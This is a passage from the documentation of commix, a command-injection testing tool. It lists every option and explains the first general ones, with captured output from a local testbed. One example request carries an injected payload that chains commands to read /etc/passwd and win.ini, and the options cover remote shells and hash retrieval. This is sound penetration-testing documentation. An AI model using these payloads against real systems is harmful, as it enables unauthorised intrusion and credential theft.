This guide breaks down every critical option, command, and technique you need to master commix’s full range of features and capabilities.

Where a section shows a **PoC**, the lines under it are what that run actually printed, captured
against the [commix-testbed](https://github.com/commixproject/commix-testbed) running locally - so
the output is the tool's own rather than a reconstruction of it. The port it answers on is only
whatever that run mapped it to, and two of the scenarios are not served by its Apache at all - the
JavaScript and the Java one each run as a standalone server on a port of their own. A PoC taken
anywhere other than the testbed's own site names the address it was taken against.

```
Usage: python commix.py [option(s)]

Options:
  -h                    Show help and exit.
  -hh                   Show advanced help message and exit.

  General:
    These options relate to general matters.

    -v VERBOSE          Verbosity level (0-4, Default: 0).
    --install           Install commix to your system.
    --version           Show version number and exit.
    --update            Check for updates (apply if any) and exit.
    --output-dir=OUT..  Set custom output directory path.
    -s SESSION_FILE     Load session from a stored (.sqlite) file.
    --flush-session     Flush session files for current target.
    --ignore-session    Ignore results stored in session file.
    -t TRAFFIC_FILE     Log all HTTP traffic into a textual file.
    --har=HAR           Log all HTTP traffic into a HAR file.
    --eta               Display for each output the estimated time of arrival.
    --no-truncate       Disable console output truncation.
    --time-limit=TIM..  Run with a time limit in seconds (e.g. 3600).
    --batch             Never ask for user input, use the default behaviour.
    --skip-heuristics   Skip heuristic detection for code injection.
    --codec=CODEC       Force codec for character encoding (e.g. 'ascii').
    --charset=CHARSET   Blind injection charset (e.g. '0123456789abcdef').
    --check-internet    Check internet connection before assessing the target.
    --answers=ANSWERS   Set predefined answers (e.g. 'quit=N,follow=N').
    --abort-on-empty    Abort data retrieval on empty results.
    -c CONFIG_FILE      Load options from a configuration INI file.
    --save=SAVE_CONFIG  Save options to a configuration INI file.
    --parse-errors      Parse and display shell/interpreter errors from
                        responses.
    --results-file=R..  Store findings of every target to a CSV file.
    --report-json=RE..  Store run results to a JSON file.

  Target:
    This options has to be provided, to define the target URL.

    -u URL, --url=URL   Target URL.
    --url-reload        Reload target URL after command execution.
    -l LOGFILE          Parse target from HTTP proxy log file (or HAR export).
    -m BULKFILE         Scan multiple targets given in a textual file.
    -r REQUESTFILE      Load HTTP request from a file.
    --crawl=CRAWLDEPTH  Crawl the website starting from the target URL
                        (Default: 1).
    --crawl-exclude=..  Regexp to exclude pages from crawling (e.g. 'logout').
    --second-url=SEC..  Resulting page URL searched for second-order response.
    --second-req=SEC..  Load second-order HTTP request from file.
    --scope=SCOPE       Regexp to filter targets (e.g.
                        '(www)?\.target\.(com|net|org)').
    --forms             Parse and test forms on target URL (requires '--
                        crawl').
    --openapi=OPENAPI   Derive target(s) from an OpenAPI (Swagger)
                        specification (file/URL).
    --openapi-base=O..  Base URL for a specification that names no host of its
                        own.
    --openapi-tags=O..  Only derive target(s) from operations carrying these
                        tag(s).
    -x SITEMAP_URL      Parse target(s) from remote sitemap(.xml) file.
    --method=METHOD     Force usage of given HTTP method (e.g. 'PUT').

  Request:
    These options can be used to specify how to connect to the target URL.

    -d DATA, --data=..  Data string to be sent through POST.
    --host=HOST         HTTP Host header.
    --referer=REFERER   HTTP Referer header.
    --user-agent=AGENT  HTTP User-Agent header.
    --random-agent      Use a randomly selected HTTP User-Agent header.
    --mobile            Imitate smartphone through HTTP User-Agent header.
    --param-del=PDEL    Set character for splitting parameter values.
    --cookie=COOKIE     HTTP Cookie header.
    --load-cookies=L..  File containing cookies in Netscape/wget format.
    --live-cookies=L..  Live cookies file used for loading up-to-date values.
    --cookie-del=CDEL   Set character for splitting cookie values.
    --http1.0           Force requests to use the HTTP/1.0 protocol.
    -H HEADER, --hea..  Extra header (e.g. 'X-Forwarded-For: 127.0.0.1').
    --headers=HEADERS   Extra headers (e.g. 'Accept-Language: fr\nETag: 123').
    --auth-file=AUTH..  HTTP authentication PEM cert/private key file.
    --hpp               Use HTTP parameter pollution method.
    --proxy=PROXY       Use a proxy to connect to the target URL
                        ('(http|https|socks4|socks5)://address:port').
    --tor               Use the Tor network.
    --tor-port=TOR_P..  Set Tor proxy port (Default: 9050/9150, or 8123/8118
                        for HTTP).
    --tor-type=TOR_T..  Set Tor proxy type (HTTP, SOCKS4 or SOCKS5 (default)).
    --check-tor         Check to see if Tor is used properly.
    --auth-url=AUTH_..  Login panel URL.
    --auth-data=AUTH..  Login parameters and data.
    --auth-type=AUTH..  HTTP authentication type (Basic, Digest, Bearer).
    --auth-cred=AUTH..  HTTP authentication credentials (e.g. 'admin:admin').
    --abort-code=ABO..  Abort on (problematic) HTTP error code(s) (e.g. 401).
    --ignore-code=IG..  Ignore (problematic) HTTP error code(s) (e.g. 401).
    --force-ssl         Force usage of SSL/HTTPS.
    --chunked           Use HTTP chunked transfer encoded (POST) requests.
    --proxy-file=PRO..  Load proxy list from a file.
    --proxy-freq=PRO..  Requests between change of proxy from a given list.
    --proxy-cred=PRO..  Proxy authentication credentials (name:password).
    --ignore-proxy      Ignore system default proxy settings.
    --ignore-redirects  Ignore redirection attempts.
    --ignore-timeouts   Ignore connection timeouts.
    --randomize=RAND..  Randomly change value for given parameter(s).
    --retry-on=RETRY..  Retry request on regexp matching content (e.g.
                        'drop').
    --preprocess=PRE..  Use given script(s) for preprocessing (request).
    --postprocess=PO..  Use given script(s) for postprocessing (response).
    --safe-url=SAFE_..  URL address to visit frequently during testing.
    --safe-post=SAFE..  POST data to send to a safe URL.
    --safe-req=SAFE_..  Load safe HTTP request from a file.
    --safe-freq=SAFE..  Regular requests between visits to a safe URL.
    --csrf-token=CSR..  Parameter used to hold anti-CSRF token.
    --csrf-url=CSRF_..  URL address to visit for extraction of anti-CSRF
                        token.
    --csrf-method=CS..  HTTP method to use during anti-CSRF token page visit.
    --csrf-data=CSRF..  POST data to send during anti-CSRF token page visit.
    --csrf-retries=C..  Retries for anti-CSRF token retrieval (default 0).
    --param-encoding..  Encoding a parameter's value is carried in (e.g.
                        'addr=base64').
    --skip-urlencode    Skip URL encoding of payload data.
    --skip-xmlencode    Skip safe encoding of payload data for SOAP/XML.
    --timeout=TIMEOUT   Seconds to wait before timeout connection (Default:
                        30).
    --retries=RETRIES   Retries when the connection timeouts (Default: 3).
    --delay=DELAY       Seconds to delay between each HTTP request.
    --jitter=JITTER     Seconds of random variation added to '--delay'.
    --drop-set-cookie   Ignore Set-Cookie header from response.

  Enumeration:
    These options can be used to enumerate the target host.

    --all               Retrieve everything.
    --current-user      Retrieve current user name.
    --hostname          Retrieve current hostname.
    --is-root           Check if the current user have root privileges.
    --is-admin          Check if the current user have admin privileges.
    --sys-info          Retrieve system information.
    --users             Retrieve system users.
    --passwords         Retrieve system users password hashes.
    --privileges        Retrieve system users privileges.
    --ps-version        Retrieve PowerShell's version number.

  File access:
    These options can be used to access files on the target host.

    --file-read=FILE..  Read a file from the target host.
    --file-write=FIL..  Write to a file on the target host.
    --file-dest=FILE..  Host's absolute filepath to write to.
    --common-files      Check for common files on the target host.

  Registry access:
    These options can be used to access the Windows registry on the target
    host.

    --reg-read          Read a Windows registry key value.
    --reg-add           Write a Windows registry key value.
    --reg-del           Delete a Windows registry key (value).
    --reg-key=REG_KEY   Windows registry key (e.g. 'HKLM\Software\Foo').
    --reg-value=REG_..  Windows registry key value name.
    --reg-data=REG_D..  Windows registry key value data.
    --reg-type=REG_T..  Windows registry key value type (Default: 'REG_SZ').

  Modules:
    These options can be used increase the detection and/or injection
    capabilities.

    --module=MODULE     Use a specific injection module.

  Optimization:
    These options can be used to optimize the performance.

    -o                  Turn on all optimization switches.
    --no-keep-alive     Disable persistent HTTP(s) connections (Keep-Alive).
    --threads=THREADS   Max number of concurrent HTTP requests (default 1, max
                        10).

  Injection:
    These options can be used to specify which parameters to inject and to
    provide custom injection payloads.

    -p TEST_PARAMETER   Testable parameter(s).
    --skip=SKIP_PARA..  Skip testing for given parameter(s).
    --param-exclude=..  Regexp to exclude parameters from testing (e.g.
                        'ses').
    --param-filter=P..  Select testable parameter(s) by place (e.g. 'POST').
    --suffix=SUFFIX     Injection payload suffix string.
    --prefix=PREFIX     Injection payload prefix string.
    --technique=TECH    Specify injection technique(s) to use (Default:
                        'rbtf').
    --type=TYPE         Specify injection type(s) to use.
    --eval=LANG         Test for code injection (e.g. 'php').
    --skip-technique..  Specify injection technique(s) to skip.
    --test-filter=TE..  Test only the given payload boundaries (e.g. ';').
    --test-skip=TEST..  Skip the given payload boundaries (e.g. '%0a').
    --oob               Test over an out-of-band (OAST) channel (HTTP(S) or
                        DNS, see '--oob-transport').
    --oob-server=OOB..  Self-hosted interactsh server to use.
    --oob-token=OOB_..  Auth token for the out-of-band server.
    --oob-transport=..  Client the target reaches the out-of-band server with
                        (e.g. 'dns', 'curl').
    --oob-scheme=OOB..  Scheme the target reaches the out-of-band server on
                        ('http' or 'https').
    --oob-poll=OOB_P..  Seconds between out-of-band server polls (Default: 5).
    --oob-timeout=OO..  Seconds to wait for an interaction (Default: 15).
    --maxlen=MAXLEN     Set the max length of character-by-character output
                        (Default: 10000 chars).
    --time-sec=TIMESEC  Seconds to delay the OS response.
    --tmp-path=TMP_P..  Set the absolute path of web server's temp directory.
    --web-root=WEB_R..  Set the web server document root directory (e.g.
                        '/var/www').
    --interpreter=IN..  Specify an alternative interpreter to build payloads
                        with (e.g. 'Python').
    --os-cmd=OS_CMD     Execute a single operating system command.
    --os-shell          Prompt for a command shell.
    --pty               Upgrade a built-in-handler reverse/bind TCP session to
                        a full interactive PTY (Unix target only).
    --os=OS             Force back-end operating system (e.g. 'Windows' or
                        'Unix-like').
    --proof             Prove exploitation of the detected injection point(s).
    --tamper=TAMPER     Use given script(s) for tampering injection data.
    --msf-path=MSF_P..  Set a local path where metasploit is installed.
    --priv-esc          Suggest local privilege-escalation exploits as soon as
                        a Meterpreter session opens.

  Detection:
    These options can be used to customize the detection phase.

    --level=LEVEL       Level of tests to perform (1-3, Default: 1).
    --string=STRING     String to match in the page when the injected
                        condition is true.
    --not-string=NOT..  String to match in the page when the injected
                        condition is false.
    --regexp=REGEXP     Regexp to match in the page when the injected
                        condition is true.
    --code=CODE         HTTP code to match when the injected condition is
                        true.
    --lengths           Compare pages based only on their content length.
    --null-connection   Retrieve the boolean-based page's length without its
                        body.
    --mine-params       Mine for hidden (unlinked) parameters to test.
    --mine-endpoints    Mine for endpoints named in the scripts a page loads.
    --jwt               Check the request's JSON Web Token and test its 'kid'.
    --skip-calc         Skip the mathematic calculation during the detection
                        phase.
    --skip-subst        Confirm the time-based technique with a plain,
                        uncomputed delay, instead of command substitution.
    --skip-empty        Skip testing the parameter(s) with empty value(s).
    --skip-static       Skip testing the parameter(s) that do not appear to be
                        dynamic.
    --titles            Compare pages based only on their titles.
    --text-only         Compare pages based only on their textual content.
    --disable-stats     Disable the statistical model for detecting the delay.
    --failed-tries=F..  Set a number of failed injection tries, in file-based
                        technique.
    --smart             Perform thorough tests only if positive heuristic(s).

  Miscellaneous:
    -z MNEMONICS        Use short mnemonics (e.g. 'flu,bat,tec=rt').
    --dependencies      Check for missing (optional) third-party dependencies.
    --ignore-depende..  Ignore all required third-party library dependencies.
    --list-tampers      Display list of available tamper scripts.
    --alert=ALERT       Run host OS command(s) when injection point is found.
    --no-logging        Disable logging to a file.
    --purge             Safely remove all content from commix data directory.
    --cleanup           Remove what this run itself wrote to the target ('--
                        file-write', '--reg-add'), right after writing it.
    --unstable          Adjust options for unstable connections.
    --skip-waf          Skip heuristic detection of WAF/IPS protection.
    --offline           Work in offline mode.
    --wizard            Simple wizard interface for beginner users.
    --disable-coloring  Disable console output coloring.
```
---

Below is an exhaustive breakdown of all options and switches together with examples.

> [!NOTE]
> Example outputs are captures from the build that was current when each was written. The number of
> HTTP(S) requests, the payload tokens and the paths a payload writes to change between builds and
> between installations of the same target.

## Contents

- [General options](#general-options)
  - [Show help message](#show-help-message)
  - [Show advanced help message](#show-advanced-help-message)
  - [Output verbosity](#output-verbosity)
  - [System-wide installation](#system-wide-installation)
  - [Display current version](#display-current-version)
  - [Update to latest development version](#update-to-latest-development-version)
  - [Set custom output directory path](#set-custom-output-directory-path)
  - [Resume from stored session data](#resume-from-stored-session-data)
  - [Flush stored session data](#flush-stored-session-data)
  - [Ignore stored session data](#ignore-stored-session-data)
  - [Log all HTTP traffic into a textual file](#log-all-http-traffic-into-a-textual-file)
  - [Log all HTTP traffic into a HAR file](#log-all-http-traffic-into-a-har-file)
  - [Display the estimated time of arrival](#display-the-estimated-time-of-arrival)
  - [Disable console output truncation](#disable-console-output-truncation)
  - [Store run results to a JSON file](#store-run-results-to-a-json-file)
  - [Store findings of every target to a CSV file](#store-findings-of-every-target-to-a-csv-file)
  - [Set time limit for the scan to complete](#set-time-limit-for-the-scan-to-complete)
  - [Act in non-interactive mode](#act-in-non-interactive-mode)
  - [Skip heuristic detection during the scan](#skip-heuristic-detection-during-the-scan)
  - [Force specific codec on each request](#force-specific-codec-on-each-request)
  - [Specify custom set of characters](#specify-custom-set-of-characters)
  - [Check internet access before scanning](#check-internet-access-before-scanning)
  - [Predefine answers to interactive questions](#predefine-answers-to-interactive-questions)
  - [Abort data retrieval on empty results](#abort-data-retrieval-on-empty-results)
  - [Parse shell and interpreter errors from the response](#parse-shell-and-interpreter-errors-from-the-response)
  - [Save options to a configuration INI file](#save-options-to-a-configuration-ini-file)
  - [Load options from a configuration INI file](#load-options-from-a-configuration-ini-file)
- [Target options](#target-options)
  - [Target URL](#target-url)
  - [Reload target URL (on each request)](#reload-target-url-on-each-request)
  - [Parse target(s) from proxy log file](#parse-targets-from-proxy-log-file)
  - [Load multiple targets enlisted in a file](#load-multiple-targets-enlisted-in-a-file)
  - [Load HTTP request from a file](#load-http-request-from-a-file)
  - [Crawl website starting from target URL](#crawl-website-starting-from-target-url)
  - [Exclude pages from website crawling](#exclude-pages-from-website-crawling)
  - [Read the result from a second-order page](#read-the-result-from-a-second-order-page)
  - [Load the second-order request from a file](#load-the-second-order-request-from-a-file)
  - [Filter targets by scope](#filter-targets-by-scope)
  - [Test HTML forms](#test-html-forms)
  - [Scan URLs from `sitemap.xml`](#scan-urls-from-sitemapxml)
  - [Derive targets from an OpenAPI (Swagger) description](#derive-targets-from-an-openapi-swagger-description)
  - [Set the base URL of a host-less description](#set-the-base-url-of-a-host-less-description)
  - [Restrict extraction to tagged operations](#restrict-extraction-to-tagged-operations)
  - [Force HTTP method usage](#force-http-method-usage)
- [Request options](#request-options)
  - [HTTP data](#http-data)
  - [`Host` HTTP header](#host-http-header)
  - [`Referer` HTTP header](#referer-http-header)
  - [`User-Agent` HTTP header](#user-agent-http-header)
  - [Use random `User-Agent` HTTP header](#use-random-user-agent-http-header)
  - [Imitate a smartphone](#imitate-a-smartphone)
  - [Set parameters splitting character](#set-parameters-splitting-character)
  - [Set the encoding a parameter's value is carried in](#set-the-encoding-a-parameters-value-is-carried-in)
  - [Set custom `Cookie` header values](#set-custom-cookie-header-values)
  - [Load cookies from a file](#load-cookies-from-a-file)
  - [Load up-to-date cookies from a file](#load-up-to-date-cookies-from-a-file)
  - [Set cookies splitting character](#set-cookies-splitting-character)
  - [Force `HTTP/1.0` protocol](#force-http10-protocol)
  - [Set extra HTTP header (single)](#set-extra-http-header-single)
  - [Set extra HTTP headers (bulk)](#set-extra-http-headers-bulk)
  - [Send a parameter twice, to be read differently](#send-a-parameter-twice-to-be-read-differently)
  - [Route all traffic through a specified proxy](#route-all-traffic-through-a-specified-proxy)
  - [Enable sending requests over Tor](#enable-sending-requests-over-tor)
  - [Specify Tor proxy port](#specify-tor-proxy-port)
  - [Set the Tor proxy type](#set-the-tor-proxy-type)
  - [Check that traffic goes through Tor](#check-that-traffic-goes-through-tor)
  - [Specify login page URL](#specify-login-page-url)
  - [Specify authentication data](#specify-authentication-data)
  - [Specify HTTP authentication type](#specify-http-authentication-type)
  - [Set HTTP authentication credentials](#set-http-authentication-credentials)
  - [Authenticate with a client certificate](#authenticate-with-a-client-certificate)
  - [Set HTTP status code(s) to abort](#set-http-status-codes-to-abort)
  - [Set HTTP status code(s) to ignore](#set-http-status-codes-to-ignore)
  - [Force HTTPS usage](#force-https-usage)
  - [Use chunked transfer encoding](#use-chunked-transfer-encoding)
  - [Load a proxy list from a file](#load-a-proxy-list-from-a-file)
  - [Set how often the proxy changes](#set-how-often-the-proxy-changes)
  - [Set proxy authentication credentials](#set-proxy-authentication-credentials)
  - [Ignore system proxy settings](#ignore-system-proxy-settings)
  - [Ignore HTTP redirects during scanning](#ignore-http-redirects-during-scanning)
  - [Ignore connection timeouts](#ignore-connection-timeouts)
  - [Randomly change the value of given parameters](#randomly-change-the-value-of-given-parameters)
  - [Retry a request on matching content](#retry-a-request-on-matching-content)
  - [Process the request on its way out, and the response on its way back](#process-the-request-on-its-way-out-and-the-response-on-its-way-back)
  - [Visit a safe URL during testing](#visit-a-safe-url-during-testing)
  - [Send POST data to the safe URL](#send-post-data-to-the-safe-url)
  - [Load the safe request from a file](#load-the-safe-request-from-a-file)
  - [Set how often the safe URL is visited](#set-how-often-the-safe-url-is-visited)
  - [Set the parameter holding the anti-CSRF token](#set-the-parameter-holding-the-anti-csrf-token)
  - [Set the page the anti-CSRF token is read from](#set-the-page-the-anti-csrf-token-is-read-from)
  - [Set the method used for the anti-CSRF token page](#set-the-method-used-for-the-anti-csrf-token-page)
  - [Set the data sent to the anti-CSRF token page](#set-the-data-sent-to-the-anti-csrf-token-page)
  - [Set the retries for anti-CSRF token retrieval](#set-the-retries-for-anti-csrf-token-retrieval)
  - [Skip URL encoding of payload data](#skip-url-encoding-of-payload-data)
  - [Skip safe encoding of payload data for SOAP/XML](#skip-safe-encoding-of-payload-data-for-soapxml)
  - [Set connection timeout](#set-connection-timeout)
  - [Set number of retry failed connection attempts](#set-number-of-retry-failed-connection-attempts)
  - [Set delay between HTTP requests](#set-delay-between-http-requests)
  - [Add random variation to the delay between requests](#add-random-variation-to-the-delay-between-requests)
  - [Ignore `Set-Cookie` headers](#ignore-set-cookie-headers)
- [Enumeration options](#enumeration-options)
  - [Retrieve all available target information](#retrieve-all-available-target-information)
  - [Retrieve current username](#retrieve-current-username)
  - [Retrieve hostname](#retrieve-hostname)
  - [Check if current user has root privileges](#check-if-current-user-has-root-privileges)
  - [Check if current user has administrative privileges](#check-if-current-user-has-administrative-privileges)
  - [Retrieve detailed system information](#retrieve-detailed-system-information)
  - [Retrieve a list of user accounts](#retrieve-a-list-of-user-accounts)
  - [Attempt to retrieve password hashes](#attempt-to-retrieve-password-hashes)
  - [Retrieve detailed privilege information](#retrieve-detailed-privilege-information)
  - [Retrieve installed PowerShell version](#retrieve-installed-powershell-version)
- [File Access options](#file-access-options)
  - [Read and display contents of a target file](#read-and-display-contents-of-a-target-file)
  - [Write arbitrary content to a target file](#write-arbitrary-content-to-a-target-file)
  - [Set absolute target path for file write or upload](#set-absolute-target-path-for-file-write-or-upload)
  - [Check for common files on the target](#check-for-common-files-on-the-target)
- [Registry Access options](#registry-access-options)
  - [Read a Windows registry key value](#read-a-windows-registry-key-value)
  - [Write a Windows registry key value](#write-a-windows-registry-key-value)
  - [Delete a Windows registry key, or a single value of it](#delete-a-windows-registry-key-or-a-single-value-of-it)
  - [Registry key, value, data and type](#registry-key-value-data-and-type)
- [Modules](#modules)
  - [Activate the `shellshock` injection module](#activate-the-shellshock-injection-module)
- [Optimization options](#optimization-options)
  - [Turn on all optimization switches](#turn-on-all-optimization-switches)
  - [Disable persistent HTTP(S) connections](#disable-persistent-https-connections)
  - [Concurrent HTTP(S) requests](#concurrent-https-requests)
- [Injection options](#injection-options)
  - [Test only specified parameter(s)](#test-only-specified-parameters)
  - [Skip testing specified parameter(s)](#skip-testing-specified-parameters)
  - [Exclude parameters from testing by name](#exclude-parameters-from-testing-by-name)
  - [Select testable parameters by place](#select-testable-parameters-by-place)
  - [Append custom string (to all injection payloads)](#append-custom-string-to-all-injection-payloads)
  - [Prepend custom string (to all injection payloads)](#prepend-custom-string-to-all-injection-payloads)
  - [Use tamper scripts to modify payloads](#use-tamper-scripts-to-modify-payloads)
  - [Select technique(s) to use during testing](#select-techniques-to-use-during-testing)
  - [Select injection type(s) to use during testing](#select-injection-types-to-use-during-testing)
  - [Test for code injection](#test-for-code-injection)
  - [Skip specified injection technique(s)](#skip-specified-injection-techniques)
  - [Select or skip the boundaries a technique is tried with](#select-or-skip-the-boundaries-a-technique-is-tried-with)
  - [Set maximum output length](#set-maximum-output-length)
  - [Set delay duration](#set-delay-duration)
  - [Set web server temporary directory path for file uploads](#set-web-server-temporary-directory-path-for-file-uploads)
  - [Set web server document root directory for file operations](#set-web-server-document-root-directory-for-file-operations)
  - [Choosing a document root when none is given](#choosing-a-document-root-when-none-is-given)
  - [Use an alternative interpreter for payloads](#use-an-alternative-interpreter-for-payloads)
  - [Execute a single OS command on the target and show output](#execute-a-single-os-command-on-the-target-and-show-output)
  - [Prompt for an interactive command shell](#prompt-for-an-interactive-command-shell)
  - [Upgrade a reverse/bind shell to a full PTY](#upgrade-a-reversebind-shell-to-a-full-pty)
  - [Force OS detection to Windows or Unix/Linux for tailored payloads](#force-os-detection-to-windows-or-unixlinux-for-tailored-payloads)
  - [Prove exploitation of the injection point(s) found](#prove-exploitation-of-the-injection-points-found)
  - [Specify MSF installation path](#specify-msf-installation-path)
  - [Suggest local privilege-escalation exploits](#suggest-local-privilege-escalation-exploits)
  - [Use an out-of-band channel](#use-an-out-of-band-channel)
  - [Self-hosted out-of-band server](#self-hosted-out-of-band-server)
  - [Out-of-band server authentication token](#out-of-band-server-authentication-token)
  - [Out-of-band client](#out-of-band-client)
  - [Out-of-band scheme](#out-of-band-scheme)
  - [Out-of-band polling interval](#out-of-band-polling-interval)
  - [Out-of-band interaction timeout](#out-of-band-interaction-timeout)
- [Detection options](#detection-options)
  - [Level](#level)
  - [Say what a true answer looks like](#say-what-a-true-answer-looks-like)
  - [Mine for hidden parameters](#mine-for-hidden-parameters)
  - [Mine for endpoints named in the scripts a page loads](#mine-for-endpoints-named-in-the-scripts-a-page-loads)
  - [Audit the request's JSON Web Token](#audit-the-requests-json-web-token)
  - [Skip the mathematic calculation during the detection phase](#skip-the-mathematic-calculation-during-the-detection-phase)
  - [Confirm the time-based technique with a plain, uncomputed delay](#confirm-the-time-based-technique-with-a-plain-uncomputed-delay)
  - [Skip parameters with empty values during injection tests](#skip-parameters-with-empty-values-during-injection-tests)
  - [Skip parameters that do not appear to be dynamic](#skip-parameters-that-do-not-appear-to-be-dynamic)
  - [Compare pages by their content length](#compare-pages-by-their-content-length)
  - [Retrieve the boolean-based page's length without its body](#retrieve-the-boolean-based-pages-length-without-its-body)
  - [Compare pages by their titles](#compare-pages-by-their-titles)
  - [Compare pages by their textual content](#compare-pages-by-their-textual-content)
  - [Disable the statistical model for detecting the delay](#disable-the-statistical-model-for-detecting-the-delay)
  - [Set max number of failed attempts](#set-max-number-of-failed-attempts)
  - [Run thorough tests only on positive heuristics](#run-thorough-tests-only-on-positive-heuristics)
- [Miscellaneous options](#miscellaneous-options)
  - [Use short mnemonics for options](#use-short-mnemonics-for-options)
  - [Check for missing third-party dependencies](#check-for-missing-third-party-dependencies)
  - [Ignore all required third-party dependencies](#ignore-all-required-third-party-dependencies)
  - [Available tamper scripts](#available-tamper-scripts)
  - [Show available tamper scripts](#show-available-tamper-scripts)
  - [Alert on successful injection detection](#alert-on-successful-injection-detection)
  - [Disable file logging](#disable-file-logging)
  - [Safely remove all data directory content](#safely-remove-all-data-directory-content)
  - [Remove what this run wrote to the target](#remove-what-this-run-wrote-to-the-target)
  - [Adjust options for unstable connections](#adjust-options-for-unstable-connections)
  - [Skip heuristic WAF/IPS detection](#skip-heuristic-wafips-detection)
  - [Run in offline mode](#run-in-offline-mode)
  - [Use simple wizard interface for beginners](#use-simple-wizard-interface-for-beginners)
  - [Disable colored console output](#disable-colored-console-output)
- [Advanced usage tips](#advanced-usage-tips)
  - [Parsing target addresses from piped input (`stdin`)](#parsing-target-addresses-from-piped-input-stdin)
  - [What a run exits with](#what-a-run-exits-with)
  - [Using `SOCKS` proxies](#using-socks-proxies)
  - [Bridging `SOCKS` with `HTTP` proxy for traffic inspection](#bridging-socks-with-http-proxy-for-traffic-inspection)
- [Exploitation Guides](#exploitation-guides)


# General options

These options control the overall behavior of the tool, such as managing sessions, setting verbosity levels, controlling output formats, and configuring global runtime parameters. Use these to customize how commix interacts with the target and how it reports results.

### Show help message
Switch: `-h`

Display the general help message with usage syntax and a categorized list of all available options. Useful for quick reference or to explore the full range of features and switches. Typically the first step when getting familiar with the tool or verifying available flags before launching an attack.

```bash
python commix.py -h
```

### Show advanced help message
Switch: `-hh`

This switch prints every option commix accepts, grouped as in the sections below. The `-h` switch prints only the options a first run is usually made of, so that the list stays readable; `-hh` is the one to reach for when looking for something specific.

```bash
python commix.py -hh
```

### Output verbosity
Option: `-v VERBOSE`

This option increases the verbosity level, providing progressively deeper insights into the tool’s internal processes. It is invaluable for troubleshooting, debugging, and gaining a clear understanding of each step commix takes during testing.

**Verbosity levels:**
- `0`: Displays only essential information and high-level results. Ideal for routine scans where you want concise output without additional debug details.
- `1`: Enables simple debugging information including key events and warnings. Useful for identifying general issues without overwhelming detail.
- `2`: In addition to level `1` output, shows all HTTP requests sent by commix. This allows you to verify exactly what data and headers are being transmitted to the target server.
- `3`: Extends level `2` by also displaying HTTP response headers received from the server. This helps to analyze server behavior, headers, cookies, redirects, and error codes during testing.
- `4`: Provides the most comprehensive output, including complete HTTP request and response bodies. This level is essential for in-depth debugging, allowing you to inspect payloads, server responses, and data exchange in detail to troubleshoot complex injection points or server issues.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" -v3
```

**PoC:** at `-v3`, each request and the response headers
that came back for it are printed, on top of the ordinary progress messages:

```text
[07:56:09] [traffic] HTTP request [#1]:
GET /scenarios/regular/GET/classic.php?addr=127.0.0.1&DNZV=%3Bcat%20/etc/passwd%7Ctype%20C%3A%5CWindows%5Cwin.ini%26%26dir%20../../%7C%7C%24%28cat%20/etc/passwd%29 HTTP/1.1
Host: localhost:8081

[07:56:12] [traffic] HTTP response [#1] (200):
Server: Apache/2.4.7 (Ubuntu)
X-Powered-By: PHP/5.5.9-1ubuntu4.6
Content-Type: text/html
```

### System-wide installation
Switch: `--install`

This option installs commix system-wide, making it accessible globally from any location on your system. It is especially useful if you plan to use commix regularly and want to integrate it into your long-term penetration testing toolkit. By installing commix, you streamline workflow and avoid needing to run it from its local directory each time.

> [!NOTE]
> - This option requires administrator privileges to install correctly system-wide.
> - After installation, you can invoke commix simply using `commix` from any terminal session.

```bash
sudo python commix.py --install
```

If the above method doesn’t work, you can manually clone the official commix repository and install it using Python’s standard setup script. This approach gives you direct access to the latest source code and provides a flexible installation process.

```bash
git clone https://github.com/commixproject/commix.git
cd commix
sudo python setup.py install
```

> [!NOTE]
> - This method downloads the most recent source code and installs commix system-wide.
> - Administrator privileges are required to place files in system directories and create executable launcher scripts.
> - After installation, you can run `commix` from any terminal session without specifying its full path.
> - To avoid permission issues or keep commix isolated, consider installing it inside a Python virtual environment instead.

### Display current version
Switch: `--version`

This option displays the currently installed version of commix. It is useful for verifying that the tool has been correctly installed and for determining whether you're running the latest version. Use this before a scan to ensure compatibility, access to the latest features, and to avoid bugs fixed in newer releases.

> [!NOTE]
> - Helps confirm successful installation.
> - Useful for troubleshooting and when reporting issues, as version information is often required.

```bash
python commix.py --version
```

```text
vN.N.devXYZ
```

### Update to latest development version
Switch: `--update`

This option ensures that you are using the most up-to-date exploit techniques and features. Keeping the tool updated improves detection accuracy and allows you to leverage the latest security research.

> [!NOTE]
> - This option requires that commix was installed via `git clone` from the official repository. The update mechanism uses `Git` to fetch the latest revision and fast-forward the clone to it.
> - Local changes are never discarded: with any file git tracks changed, or with commits of the clone's own, the update is not applied and commix says why. See [Download and update](https://github.com/commixproject/commix/wiki/Download-and-update).
> - If you are running commix from a static release package (such as a `ZIP` archive), `--update` does not replace any files; it says whether a newer version exists and where to download it.

```bash
python commix.py --update
```

### Set custom output directory path
Option: `--output-dir=OUTDIR`

This option allows you to define a custom directory for storing session data, result files, and logs generated during a scan. By default, commix saves these files in a subdirectory named output within the current working directory. Using this option improves file organization - especially when handling multiple targets or running scans in different environments - by directing results to a location of your choice.

> [!NOTE]
> - The specified directory will be created if it doesn't exist.
> - Useful for keeping scan data centralized, especially when automating or logging multiple engagements.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --output-dir="/tmp/commix_reports"
```

**PoC:** the directory is created if missing, and the
run's log file is written under it instead of the default `.output/` location:

```text
[07:55:04] [info] Created missing output directory '/tmp/commix_reports_demo'.
[07:55:07] [info] Fetched data logged to text files under '/tmp/commix_reports_demo/localhost_8081/logs.txt'.
```

### Resume from stored session data
Option: `-s SESSION_FILE`

This option allows you to load a previously saved session from a `.sqlite` file. Commix creates and maintains persistent session files for each scan, storing valuable information such as detected injection points, tested parameters, scan progress, and what was worked out about the target itself - its operating system and hardware platform - so a resumed scan does not ask the target again. By specifying this option, you can resume a scan exactly where it left off - saving time, avoiding redundant testing, and enabling deeper follow-up analysis. This is particularly useful when working on long assessments or revisiting targets at a later stage. You may also provide a custom file path if you're organizing session data for multiple targets in a central location.

> [!NOTE]
> - Sessions are automatically saved in the `.output/` directory - unless a custom path is specified.
> - Combine with `--output-dir` for streamlined session and result management.
> - Use `--ignore-session` if you want to temporarily skip loading a session without deleting it.
> - A later run against a target whose session already holds findings tests a parameter found injectable only with the
>   techniques stored for it - what was found is checked again without paying for the others. A parameter with nothing
>   stored is tested with every technique, whatever was found on another. `--technique` names a different set;
>   `--flush-session` and `--ignore-session` test every technique again.
> - A finding is stored with the place it was found in - the query, the body, a cookie or a header - and is
>   resumed only there. A parameter of the same name in another place of the same request is tested on its
>   own and reported on its own. A finding stored by an earlier version, which does not record its place,
